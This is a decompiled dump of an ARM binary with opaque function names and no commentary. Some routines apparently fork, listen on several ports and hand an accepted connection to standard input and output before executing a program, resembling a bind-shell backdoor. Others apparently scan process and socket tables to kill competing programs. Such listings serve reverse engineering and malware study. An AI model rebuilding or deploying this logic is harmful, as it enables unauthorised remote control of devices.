        FUN_00033238();
      }
      return;
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00017694 @ 00017694
// ---------------------------------------------------------

void FUN_00017694(int param_1)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  int iVar3;
  int *piVar4;
  undefined1 uVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  undefined4 uVar9;
  int local_c8;
  int local_c4;
  int local_bc;
  int local_70;
  int local_6c;
  int local_64;
  
  if (param_1 == 0) {
    param_1 = DAT_00017b50;
  }
  FUN_0003c04c();
  iVar3 = DAT_00017b54;
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b58);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_00018638(param_1);
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b5c);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_00033888();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b60);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b64);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_0003a6bc();
  FUN_0000a940();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b68);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  uVar5 = FUN_0000b840();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b6c);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = uVar5;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_000329cc();
  iVar8 = FUN_0002ef5c();
  iVar6 = 0;
  do {
    iVar7 = FUN_00047c80(*(undefined4 *)(iVar6 * 8 + iVar3),DAT_00017b70);
    if (iVar7 == 0) {
      if (iVar8 != 0) {
        iVar8 = 1;
      }
      *(char *)(iVar6 * 8 + iVar3 + 4) = (char)iVar8;
      break;
    }
    iVar6 = iVar6 + 1;
  } while (iVar6 != 0x1a);
  FUN_0002ef78();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b74);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_0002ef5c();
  FUN_0003415c();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b78);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_0001a5fc();
  uVar5 = FUN_00019c44();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b7c);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = uVar5;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_00021150();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b80);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_0002888c();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b84);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_0002e764();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b88);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  FUN_00035090();
  iVar8 = 0;
  do {
    iVar6 = FUN_00047c80(*(undefined4 *)(iVar8 * 8 + iVar3),DAT_00017b8c);
    if (iVar6 == 0) {
      *(undefined1 *)(iVar8 * 8 + iVar3 + 4) = 1;
      break;
    }
    iVar8 = iVar8 + 1;
  } while (iVar8 != 0x1a);
  iVar8 = FUN_00041ff8(DAT_00017b90,&local_70);
  puVar2 = DAT_00017b94;
  if (iVar8 == 0) goto LAB_00017ae8;
  FUN_0004133c(*DAT_00017b94,0);
  iVar8 = 4;
  do {
    puVar1 = (undefined4 *)(iVar8 + (int)puVar2);
    iVar8 = iVar8 + 4;
    FUN_0004133c(*puVar1,0);
  } while (iVar8 != 0xac);
  while (piVar4 = DAT_00017b98, *DAT_00017b98 == -1) {
    iVar8 = FUN_0004c740();
    *piVar4 = iVar8;
    if (iVar8 != 0) break;
    FUN_000419dc(1,1);
    FUN_0003a578();
    FUN_00016b68();
    iVar8 = FUN_0004bd6c(0);
    puVar2 = DAT_00017b94;
LAB_00017ae8:
    do {
      uVar9 = *(undefined4 *)(iVar8 + (int)puVar2);
      iVar6 = FUN_00041ff8(uVar9,&local_c8);
      if ((((iVar6 != 0) || (local_bc != local_64)) || (local_c8 != local_70)) ||
         (local_c4 != local_6c)) {
        FUN_0004133c(uVar9,0);
      }
      iVar8 = iVar8 + 4;
    } while (iVar8 != 0xac);
  }
  iVar8 = *piVar4;
  iVar6 = 0;
  do {
    iVar7 = FUN_00047c80(*(undefined4 *)(iVar6 * 8 + iVar3),DAT_00017b9c);
    if (iVar7 == 0) {
      iVar8 = iVar8 + 1;
      if (iVar8 != 0) {
        iVar8 = 1;
      }
      *(char *)(iVar6 * 8 + iVar3 + 4) = (char)iVar8;
      return;
    }
    iVar6 = iVar6 + 1;
  } while (iVar6 != 0x1a);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00017ba0 @ 00017ba0
// ---------------------------------------------------------

undefined4 FUN_00017ba0(int param_1)

{
  undefined4 uVar1;
  
  if (param_1 < 0) {
    return DAT_00017bd0;
  }
  if (param_1 < 6) {
    return DAT_00017bd4;
  }
  uVar1 = DAT_00017bd8;
  if (param_1 < 0x12) {
    uVar1 = DAT_00017bdc;
  }
  return uVar1;
}

// ---------------------------------------------------------
// Function: FUN_00017be0 @ 00017be0
// ---------------------------------------------------------

undefined4 FUN_00017be0(int param_1)

{
  uint uVar1;
  undefined4 uVar2;
  
  uVar2 = DAT_00017c48;
  if (-1 < param_1) {
    if (param_1 < 6) {
      uVar1 = FUN_00033818();
      uVar2 = *(undefined4 *)(DAT_00017c54 + (uVar1 & 3) * 4);
    }
    else if (param_1 < 0x12) {
      uVar1 = FUN_00033818();
      uVar2 = *(undefined4 *)(DAT_00017c4c + (uVar1 & 3) * 4);
    }
    else {
      uVar1 = FUN_00033818();
      uVar2 = *(undefined4 *)(DAT_00017c50 + (uVar1 & 3) * 4);
    }
  }
  return uVar2;
}

// ---------------------------------------------------------
// Function: FUN_00017c58 @ 00017c58
// ---------------------------------------------------------

undefined4 FUN_00017c58(void)

{
  int iVar1;
  undefined1 auStack_38 [8];
  undefined4 local_30;
  int local_c [2];
  
  local_c[0] = FUN_000420dc(0);
  if ((local_c[0] == -1) || (iVar1 = FUN_00042e40(local_c,auStack_38), iVar1 == 0)) {
    local_30 = 0xffffffff;
  }
  return local_30;
}

// ---------------------------------------------------------
// Function: FUN_00017ca4 @ 00017ca4
// ---------------------------------------------------------

void FUN_00017ca4(undefined4 param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  
  if (param_3 != 0) {
    iVar1 = 0;
    do {
      iVar1 = iVar1 + 1;
    } while (iVar1 != param_3);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00017cfc @ 00017cfc
// ---------------------------------------------------------

int FUN_00017cfc(uint param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  undefined2 local_2c;
  ushort local_2a;
  undefined4 local_28;
  undefined4 local_1c [2];
  
  iVar1 = FUN_00049ebc(2,1,0);
  if (-1 < iVar1) {
    local_1c[0] = 1;
    FUN_00049e74(iVar1,1,2,local_1c,4);
    FUN_0003cdd4(&local_2c,0x10);
    local_2a = (ushort)(param_1 >> 8) | (ushort)((param_1 & 0xff) << 8);
    local_28 = 0;
    local_2c = 2;
    iVar2 = FUN_000498e8(iVar1,&local_2c,0x10);
    if ((-1 < iVar2) && (iVar2 = FUN_00049a70(iVar1,8), -1 < iVar2)) {
      uVar3 = FUN_00041168(iVar1,3,0);
      FUN_00041168(iVar1,4,uVar3 | 0x800);
      return iVar1;
    }
    FUN_0004ce30(iVar1);
  }
  return -1;
}

// ---------------------------------------------------------
// Function: FUN_00017dd8 @ 00017dd8
// ---------------------------------------------------------

void FUN_00017dd8(void)

{
  short sVar1;
  ulonglong uVar2;
  short *psVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  char *pcVar10;
  short *psVar11;
  short *psVar12;
  short *extraout_r1;
  int iVar13;
  uint uVar14;
  uint uVar15;
  bool bVar16;
  undefined8 uVar17;
  undefined1 auStack_1fc [300];
  uint local_d0 [32];
  uint local_50 [7];
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  iVar7 = FUN_0004b584(DAT_00018448);
  if ((iVar7 != 0) || (iVar7 = FUN_000418e8(local_50 + 6), iVar7 < 0)) {
    return;
  }
  local_2c[0] = FUN_0004c740();
  if (local_2c[0] != 0) {
    FUN_0004ce30(local_34);
    local_30 = 0xffffffff;
    iVar7 = FUN_0004cfe0(local_50[6],&local_30,4);
    if (iVar7 == 4) {
      *DAT_0001844c = local_30;
    }
    FUN_0004ce30(local_50[6]);
    if (local_2c[0] < 1) {
      return;
    }
    FUN_00042258(local_2c[0],0,0);
    return;
  }
  FUN_0004ce30(local_50[6]);
  FUN_00041f2c();
  local_2c[0] = FUN_0004c740();
  if (local_2c[0] != 0) {
    if (0 < local_2c[0]) {
      FUN_0004cf50(local_34,local_2c,4);
    }
    FUN_0004ce30(local_34);
                    /* WARNING: Subroutine does not return */
    FUN_0004125c(0);
  }
  FUN_0004ce30(local_34);
  FUN_00049f9c(0x11,1);
  FUN_00049f9c(1,1);
  FUN_00049f9c(0xd,1);
  uVar8 = FUN_00033818();
  psVar3 = DAT_00018454;
  uVar2 = (ulonglong)DAT_00018450;
  DAT_00018454[3] = (short)uVar8 + (short)(uint)(uVar8 * uVar2 >> 0x23) * -10 + 0x5abe;
  iVar7 = 0;
  iVar13 = 0;
  psVar11 = (short *)(uVar8 * uVar2);
  do {
    psVar12 = DAT_00018454;
    if ((iVar13 == 3) &&
       (((sVar1 = psVar3[3], *psVar3 == sVar1 || (DAT_00018454[1] == sVar1)) ||
        (psVar11 = DAT_00018454, DAT_00018454[2] == sVar1)))) {
      *(undefined4 *)((int)local_50 + iVar7) = 0xffffffff;
      psVar3[3] = 0;
    }
    else {
      psVar12 = psVar11;
      if (psVar3[iVar13] == 0) {
        *(undefined4 *)((int)local_50 + iVar7) = 0xffffffff;
      }
      else {
        uVar17 = FUN_00017cfc(psVar3[iVar13],psVar12);
        psVar12 = (short *)((ulonglong)uVar17 >> 0x20);
        iVar9 = (int)uVar17;
        bVar16 = iVar9 == 0;
        if (-1 < iVar9) {
          bVar16 = iVar13 == 3;
        }
        *(int *)((int)local_50 + iVar7) = iVar9;
        if (bVar16) {
          sVar1 = DAT_00018454[iVar13];
          uVar17 = FUN_0002ef5c();
          psVar12 = (short *)((ulonglong)uVar17 >> 0x20);
          pcVar10 = (char *)uVar17;
          if ((pcVar10 != (char *)0x0) && (sVar1 != 0 && *pcVar10 != '\0')) {
            FUN_00044878(auStack_1fc,300,DAT_00018458,pcVar10);
            uVar17 = FUN_00044828(auStack_1fc,DAT_0001845c);
            psVar12 = (short *)((ulonglong)uVar17 >> 0x20);
            iVar9 = (int)uVar17;
            if (iVar9 != 0) {
              FUN_00044848(iVar9,DAT_00018460,sVar1);
              FUN_000444bc(iVar9);
              FUN_0004133c(auStack_1fc,0x180);
              psVar12 = extraout_r1;
            }
          }
        }
      }
    }
    iVar13 = iVar13 + 1;
    iVar7 = iVar7 + 4;
    psVar11 = psVar12;
  } while (iVar13 != 4);
  while( true ) {
    do {
      do {
        while( true ) {
          uVar8 = local_50[0];
          local_d0[0] = 0;
          iVar7 = 4;
          do {
            *(undefined4 *)(iVar7 + (int)local_d0) = 0;
            iVar7 = iVar7 + 4;
          } while (iVar7 != 0x80);
          if ((int)local_50[0] < 0) {
            uVar14 = 0xffffffff;
          }
          else {
            local_d0[local_50[0] >> 5] = local_d0[local_50[0] >> 5] | 1 << (local_50[0] & 0x1f);
            uVar14 = uVar8;
          }
          uVar4 = local_50[1];
          if ((-1 < (int)local_50[1]) &&
             (local_d0[local_50[1] >> 5] = local_d0[local_50[1] >> 5] | 1 << (local_50[1] & 0x1f),
             (int)uVar14 < (int)uVar4)) {
            uVar14 = uVar4;
          }
          uVar5 = local_50[2];
          if ((-1 < (int)local_50[2]) &&
             (local_d0[local_50[2] >> 5] = local_d0[local_50[2] >> 5] | 1 << (local_50[2] & 0x1f),
             (int)uVar14 < (int)uVar5)) {
            uVar14 = uVar5;
          }
          uVar6 = local_50[3];
          if (((-1 < (int)local_50[3]) &&
              (local_d0[local_50[3] >> 5] = local_d0[local_50[3] >> 5] | 1 << (local_50[3] & 0x1f),
              uVar15 = uVar6, (int)uVar14 < (int)uVar6)) || (uVar15 = uVar14, -1 < (int)uVar14))
          break;
          FUN_0004ccdc(0x3c);
          if (*psVar3 == 0) {
            local_50[0] = 0xffffffff;
          }
          else {
            local_50[0] = FUN_00017cfc();
          }
          if (psVar3[1] == 0) {
            local_50[1] = 0xffffffff;
          }
          else {
            local_50[1] = FUN_00017cfc();
          }
          if (psVar3[2] == 0) {
            local_50[2] = 0xffffffff;
          }
          else {
            local_50[2] = FUN_00017cfc();
          }
          if (psVar3[3] == 0) {
            local_50[3] = 0xffffffff;
          }
          else {
            local_50[3] = FUN_00017cfc();
          }
        }
        local_50[4] = 0x1e;
        local_50[5] = 0;
        iVar7 = FUN_00041df0(uVar15 + 1,local_d0,0,0,local_50 + 4);
      } while (iVar7 < 1);
      if (((-1 < (int)uVar8) && (((int)local_d0[uVar8 >> 5] >> (uVar8 & 0x1f) & 1U) != 0)) &&
         (iVar7 = FUN_00049874(uVar8,0,0), -1 < iVar7)) {
        iVar13 = FUN_0004c740();
        if (iVar13 == 0) {
          iVar13 = 0;
          goto LAB_0001834c;
        }
        FUN_0004ce30(iVar7);
      }
      if (((-1 < (int)uVar4) && (((int)local_d0[uVar4 >> 5] >> (uVar4 & 0x1f) & 1U) != 0)) &&
         (iVar7 = FUN_00049874(uVar4,0,0), -1 < iVar7)) {
        iVar13 = FUN_0004c740();
        if (iVar13 == 0) {
          iVar13 = 1;
          uVar14 = uVar4;
          goto LAB_0001840c;
        }
        FUN_0004ce30(iVar7);
      }
      if (((-1 < (int)uVar5) && (((int)local_d0[uVar5 >> 5] >> (uVar5 & 0x1f) & 1U) != 0)) &&
         (iVar7 = FUN_00049874(uVar5,0,0), -1 < iVar7)) {
        iVar13 = FUN_0004c740();
        if (iVar13 == 0) {
          iVar13 = 2;
          uVar14 = uVar5;
          goto LAB_0001840c;
        }
        FUN_0004ce30(iVar7);
      }
    } while ((((int)uVar6 < 0) || (((int)local_d0[uVar6 >> 5] >> (uVar6 & 0x1f) & 1U) == 0)) ||
            (iVar7 = FUN_00049874(uVar6,0,0), iVar7 < 0));
    iVar13 = FUN_0004c740();
    if (iVar13 == 0) break;
    FUN_0004ce30(iVar7);
  }
  iVar13 = 3;
  uVar14 = uVar6;
LAB_0001840c:
  if (-1 < (int)uVar8) {
    FUN_0004ce30(uVar8);
  }
  uVar8 = uVar14;
  if (iVar13 == 1) {
LAB_00018360:
    if (-1 < (int)uVar5) {
      FUN_0004ce30(uVar5);
    }
    uVar8 = uVar14;
    if (iVar13 == 3) goto LAB_00018380;
  }
  else {
LAB_0001834c:
    if (-1 < (int)uVar4) {
      FUN_0004ce30(uVar4);
    }
    uVar14 = uVar8;
    if (iVar13 != 2) goto LAB_00018360;
  }
  if (-1 < (int)uVar6) {
    FUN_0004ce30(uVar6);
  }
LAB_00018380:
  FUN_0004ce30(uVar8);
  FUN_00041f2c();
  FUN_000413c0(iVar7,0);
  FUN_000413c0(iVar7,1);
  FUN_000413c0(iVar7,2);
  if (2 < iVar7) {
    FUN_0004ce30(iVar7);
  }
  FUN_0004be30(DAT_00018468,DAT_00018464,0);
  FUN_0004be30(DAT_00018470,DAT_0001846c,DAT_00018464,0);
  FUN_0004be30(DAT_00018478,DAT_00018474,0);
  FUN_0004be30(DAT_0001847c,DAT_00018464,0);
                    /* WARNING: Subroutine does not return */
  FUN_0004125c(1);
}

// ---------------------------------------------------------
// Function: FUN_00018480 @ 00018480
// ---------------------------------------------------------

bool FUN_00018480(void)

{
  int *piVar1;
  bool bVar2;
  int iVar3;
  
  iVar3 = FUN_0004b584(DAT_000184dc);
  piVar1 = DAT_000184e0;
  if ((iVar3 == 0) && ((*DAT_000184e0 < 1 || (iVar3 = FUN_0004178c(), iVar3 != 0)))) {
    *piVar1 = -1;
    FUN_00017dd8();
    bVar2 = 0 < *piVar1;
  }
  else {
    bVar2 = true;
  }
  return bVar2;
}

// ---------------------------------------------------------
// Function: FUN_000184e4 @ 000184e4
// ---------------------------------------------------------

undefined4 FUN_000184e4(void)

{
  return *DAT_000184f0;
}

// ---------------------------------------------------------
// Function: FUN_000184f4 @ 000184f4
// ---------------------------------------------------------

int FUN_000184f4(void)

{
  int iVar1;
  int extraout_r1;
  
  iVar1 = DAT_0001853c;
  if (0 < *DAT_00018538) {
    FUN_0003e4c4(*DAT_00018540);
    iVar1 = extraout_r1 * 0x60 + DAT_00018544;
  }
  return iVar1;
}

// ---------------------------------------------------------
// Function: FUN_00018548 @ 00018548
// ---------------------------------------------------------

void FUN_00018548(void)

{
  int *piVar1;
  int iVar2;
  int extraout_r1;
  
  piVar1 = DAT_00018590;
  if (1 < *DAT_00018588) {
    iVar2 = *DAT_00018590;
    *DAT_0001858c = *DAT_0001858c + 1;
    FUN_0003e4c4(iVar2 + 1);
    *piVar1 = extraout_r1;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00018594 @ 00018594
// ---------------------------------------------------------

bool FUN_00018594(void)

{
  return *DAT_000185b8 <= *DAT_000185b4;
}

// ---------------------------------------------------------
// Function: FUN_000185bc @ 000185bc
// ---------------------------------------------------------

void FUN_000185bc(void)

{
  *DAT_000185cc = 0;
  return;
}

// ---------------------------------------------------------
// Function: FUN_000185d0 @ 000185d0
// ---------------------------------------------------------

void FUN_000185d0(char *param_1)

{
  int iVar1;
  
  if ((param_1 != (char *)0x0) && (*param_1 != '\0')) {
    iVar1 = *DAT_00018630;
    if (iVar1 < 8) {
      *DAT_00018630 = iVar1 + 1;
    }
    else {
      iVar1 = iVar1 + -1;
    }
    iVar1 = iVar1 * 0x60 + DAT_00018634;
    FUN_00048124(iVar1,param_1,0x5f);
    *(undefined1 *)(iVar1 + 0x5f) = 0;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00018638 @ 00018638
// ---------------------------------------------------------

void FUN_00018638(char *param_1)

{
  int iVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  char cVar5;
  int iVar6;
  char *pcVar7;
  char cVar8;
  char *pcVar9;
  int iVar10;
  
  piVar2 = DAT_0001878c;
  *DAT_00018788 = 0;
  *piVar2 = 0;
  if ((param_1 == (char *)0x0) || (cVar5 = *param_1, cVar5 == '\0')) {
    iVar10 = 0;
  }
  else {
    iVar10 = 0;
    do {
      iVar4 = DAT_00018794;
      pcVar9 = param_1;
      if (cVar5 != '\0' && cVar5 != ',') {
        do {
          pcVar9 = pcVar9 + 1;
        } while (*pcVar9 != '\0' && *pcVar9 != ',');
      }
      iVar6 = (int)pcVar9 - (int)param_1;
      if (iVar6 != 0) {
        if (*param_1 == '\t' || *param_1 == ' ') {
          do {
            iVar6 = iVar6 + -1;
            if (iVar6 == 0) goto LAB_000186c4;
            param_1 = param_1 + 1;
          } while (*param_1 == '\t' || *param_1 == ' ');
        }
        pcVar7 = param_1 + iVar6;
        do {
          cVar5 = pcVar7[-1];
          pcVar7 = pcVar7 + -1;
          if (((cVar5 != '\t' && cVar5 != ' ') && (cVar5 != '\r')) && (cVar5 != '\n')) {
            if (iVar6 - 1U < 0x5f) {
              iVar1 = iVar10 * 0x60;
              thunk_FUN_0003cfdc(iVar1 + DAT_00018794,param_1,iVar6);
              iVar10 = iVar10 + 1;
              *(undefined1 *)(iVar1 + iVar6 + iVar4) = 0;
            }
            break;
          }
          iVar6 = iVar6 + -1;
        } while (iVar6 != 0);
      }
LAB_000186c4:
      if (*pcVar9 == ',') {
        pcVar9 = pcVar9 + 1;
      }
      if (pcVar9 == (char *)0x0) break;
      cVar5 = *pcVar9;
      cVar8 = cVar5;
      if (cVar5 != '\0') {
        cVar8 = '\x01';
      }
      if (7 < iVar10) {
        cVar8 = '\0';
      }
      param_1 = pcVar9;
    } while (cVar8 != '\0');
  }
  piVar3 = DAT_00018790;
  *piVar2 = iVar10;
  *piVar3 = iVar10;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00018798 @ 00018798
// ---------------------------------------------------------

undefined4 FUN_00018798(int param_1)

{
  int iVar1;
  int iVar2;
  undefined1 auStack_150 [256];
  undefined1 auStack_50 [64];
  
  if ((0 < param_1) && (iVar1 = FUN_0004178c(param_1,0), iVar1 == 0)) {
    FUN_00044878(auStack_50,0x40,DAT_00018858,param_1);
    iVar1 = FUN_00044828(auStack_50,DAT_0001885c);
    if (iVar1 != 0) {
      iVar2 = FUN_00046c64(auStack_150,0x100,iVar1);
      if (iVar2 == 0) {
        FUN_000444bc(iVar1);
        return 0;
      }
      FUN_000444bc(iVar1);
      iVar1 = FUN_000482ac(auStack_150,0x29);
      if ((iVar1 != 0) && (*(char *)(iVar1 + 1) != '\0')) {
        if (*(char *)(iVar1 + 2) == 'Z') {
          return 0;
        }
        return 1;
      }
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00018860 @ 00018860
// ---------------------------------------------------------

void FUN_00018860(int param_1,int param_2,undefined4 param_3)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  undefined1 auStack_220 [512];
  
  if (param_2 != 0 && param_1 != 0) {
    uVar1 = FUN_00047ca0(param_2);
    if ((uVar1 < 0x200) && (iVar2 = FUN_0004cec0(param_1,0), -1 < iVar2)) {
      iVar3 = FUN_0004cfe0(iVar2,auStack_220,0x1ff);
      FUN_0004ce30(iVar2);
      iVar2 = uVar1 - iVar3;
      if (iVar2 != 0) {
        iVar2 = 1;
      }
      if ((iVar2 == 0 && -1 < iVar3) &&
         (iVar2 = FUN_00047b90(auStack_220,param_2,uVar1), iVar2 == 0)) {
        return;
      }
    }
    iVar2 = FUN_0004cec0(param_1,0x241,param_3);
    if (-1 < iVar2) {
      FUN_0004cf50(iVar2,param_2,uVar1);
      FUN_0004ce30(iVar2);
      FUN_0004133c(param_1,param_3);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001894c @ 0001894c
// ---------------------------------------------------------

int FUN_0001894c(uint param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  undefined2 local_24;
  ushort uStack_22;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  
  local_14 = 1;
  iVar1 = FUN_00049ebc(2,1,0);
  if (-1 < iVar1) {
    FUN_00049e74(iVar1,1,2,&local_14,4);
    local_20 = 0;
    local_1c = 0;
    local_18 = 0;
    _local_24 = CONCAT22((ushort)(param_1 >> 8) | (ushort)((param_1 & 0xff) << 8),2);
    iVar2 = FUN_000498e8(iVar1,&local_24,0x10);
    if ((iVar2 == 0) && (iVar2 = FUN_00049a70(iVar1,4), iVar2 == 0)) {
      uVar3 = FUN_00041168(iVar1,3,0);
      FUN_00041168(iVar1,4,uVar3 | 0x800);
      return iVar1;
    }
    FUN_0004ce30(iVar1);
  }
  return -1;
}

// ---------------------------------------------------------
// Function: FUN_00018a28 @ 00018a28
// ---------------------------------------------------------

void FUN_00018a28(int param_1)

{
  short sVar1;
  bool bVar2;
  short sVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  undefined4 uVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  undefined8 uVar15;
  int local_544;
  undefined1 local_53c [512];
  undefined1 auStack_33c [320];
  undefined1 auStack_1fc [256];
  undefined1 auStack_fc [128];
  undefined1 auStack_7c [64];
  undefined1 auStack_3c [16];
  int local_2c;
  undefined1 auStack_28 [4];
  
  iVar10 = 0;
  iVar13 = 0;
LAB_00018a40:
  if (*(int *)(iVar10 + param_1) < 0) {
    sVar1 = *(short *)(iVar13 + DAT_00018e84);
    iVar4 = FUN_0001894c(sVar1);
    *(int *)(iVar10 + param_1) = iVar4;
    if (iVar4 < 0) {
      local_544 = 0;
      do {
        iVar4 = FUN_00044828(*(undefined4 *)(local_544 + DAT_00018e88),DAT_00018e8c);
        if (iVar4 != 0) {
          while( true ) {
            iVar5 = FUN_00046c64(local_53c,0x200,iVar4);
            if (iVar5 == 0) break;
            local_2c = 0;
            iVar5 = FUN_000466d0(local_53c);
            if (((iVar5 == 3) && (iVar5 = FUN_00047c80(auStack_3c,DAT_00018e94), iVar5 == 0)) &&
               (local_2c != 0)) {
              iVar5 = FUN_000482ac(auStack_7c,0x3a);
              if ((iVar5 != 0) && (sVar3 = FUN_0004ba80(iVar5 + 1,0,0x10), sVar1 == sVar3)) {
                FUN_000444bc(iVar4);
                iVar4 = local_2c;
                if ((local_2c == 0) || (iVar5 = FUN_0004269c(DAT_00018e98), iVar5 == 0))
                goto LAB_00018a4c;
                bVar2 = false;
                goto LAB_00018b90;
              }
            }
          }
          FUN_000444bc(iVar4,DAT_00018e90,auStack_7c,auStack_3c);
        }
        local_544 = local_544 + 4;
      } while (local_544 != 8);
    }
  }
  goto LAB_00018a4c;
LAB_00018b90:
  iVar6 = FUN_00042810(iVar5);
  if (iVar6 != 0) {
    iVar6 = FUN_0004ba44(iVar6 + 0xb);
    if ((1 < iVar6) && (iVar7 = FUN_0004cba4(), iVar7 != iVar6)) {
      FUN_00044878(auStack_7c,0x40,DAT_00018e9c,iVar6);
      uVar15 = FUN_0004269c(auStack_7c);
      iVar7 = (int)uVar15;
      if (iVar7 != 0) {
        iVar12 = 0;
        uVar9 = (int)((ulonglong)uVar15 >> 0x20);
        do {
          do {
            do {
              iVar8 = FUN_00042810(iVar7,uVar9);
              iVar14 = iVar8 + 0xb;
              if (iVar8 == 0) {
LAB_00018dd4:
                FUN_000424bc(iVar7,0x140,DAT_00018ea0,auStack_7c);
                goto LAB_00018b90;
              }
              local_2c = 0;
              uVar9 = 0x140;
            } while (*(char *)(iVar8 + 0xb) == '.');
            iVar12 = iVar12 + 1;
            if (0x100 < iVar12) goto LAB_00018dd4;
            FUN_00044878(auStack_33c);
            iVar8 = FUN_00041cbc(auStack_33c,auStack_fc,0x7f);
            uVar9 = DAT_00018ea4;
          } while (iVar8 < 1);
          auStack_fc[iVar8] = 0;
          uVar15 = FUN_000466d0(auStack_fc,DAT_00018ea4,&local_2c,auStack_28 + iVar8,iVar14);
          uVar9 = (undefined4)((ulonglong)uVar15 >> 0x20);
        } while (((int)uVar15 != 1) || (iVar4 != local_2c));
        FUN_000424bc(iVar7);
        iVar7 = FUN_0004cec0(DAT_00018ea8,0);
        if (iVar7 < 0) {
          uVar11 = 0;
        }
        else {
          uVar11 = FUN_0004cfe0(iVar7,local_53c,0x1ff);
          FUN_0004ce30(iVar7);
          uVar11 = uVar11 & ~((int)uVar11 >> 0x1f);
        }
        local_53c[uVar11] = 0;
        iVar7 = FUN_00048388(local_53c,DAT_00018eac);
        if ((iVar7 == 0) && (iVar7 = FUN_00048388(local_53c,DAT_00018eb0), iVar7 == 0)) {
          iVar7 = FUN_0003d214(iVar6);
          if (iVar7 != 0) {
            FUN_00044878(auStack_7c,0x40,DAT_00018eb4,iVar6);
            iVar7 = FUN_0004cec0(auStack_7c,0);
            if (-1 < iVar7) {
              iVar12 = FUN_0004cfe0(iVar7,auStack_1fc,0xff);
              FUN_0004ce30(iVar7);
              if (0 < iVar12) {
                auStack_1fc[iVar12] = 0;
                iVar7 = FUN_00048388(auStack_1fc,DAT_00018eb8);
                if (iVar7 != 0) goto LAB_00018d98;
              }
            }
            FUN_00044878(auStack_7c,0x40,DAT_00018ea8,iVar6);
            iVar7 = FUN_0004cec0(auStack_7c,0);
